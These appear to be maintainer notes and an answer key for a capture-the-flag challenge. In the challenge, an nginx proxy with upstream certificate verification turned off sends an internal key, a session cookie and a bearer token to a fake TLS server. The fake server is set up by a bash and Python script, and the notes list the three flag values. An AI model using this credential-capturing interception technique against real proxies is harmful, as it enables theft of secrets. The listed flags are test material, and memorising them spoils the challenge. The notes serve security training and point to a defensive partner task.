# Maintainer notes

## Solution

``` bash
cd /tmp && openssl req -x509 -newkey rsa:2048 -nodes -keyout k.pem -out c.pem -days 1 -subj /CN=x >/dev/null 2>&1
cat > srv.py <<'PY'
import http.server, ssl
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        with open("/tmp/headers.txt", "a") as f: f.write(str(self.headers) + "\n")
        self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
    def log_message(self, *a): pass
s = http.server.HTTPServer(("127.0.0.1", 8443), H)
ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER); ctx.load_cert_chain("c.pem", "k.pem")
s.socket = ctx.wrap_socket(s.socket, server_side=True)
s.serve_forever()
PY
python3 srv.py &
sleep 12; curl -s http://127.0.0.1:8080/records/ >/dev/null; sleep 6
grep -i x-internal /tmp/headers.txt | head -1
grep -i '^Cookie' /tmp/headers.txt | head -1
grep -i '^Authorization' /tmp/headers.txt | head -1
```

-   `captured-key`: `HACKIN{6404da464819aff723fbbb4cccfffcbd}` in the `X-Internal-Key` header that the proxy sets.
-   `captured-cookie`: `HACKIN{f73da9577b2890d9463d342ef8fba93d}` as the value of the cookie `office`.
-   `captured-token`: `HACKIN{e8224ba02adb29f861908618d11779ec}` as the bearer token.

The proxy's `proxy_ssl_verify off` is the weakness, and the internal key is sent to whoever answers.

## Security note

The keys, cookies, and tokens are made up. The office visitor is a loop in `start.sh`,
which stands in for a clerk's browser. nginx runs as uid 101 with a read-only root
filesystem, no capabilities, and no network route. The defensive partner
`advanced-nginx-upstream-tls-001` covers the repair: verify the certificate and the name.
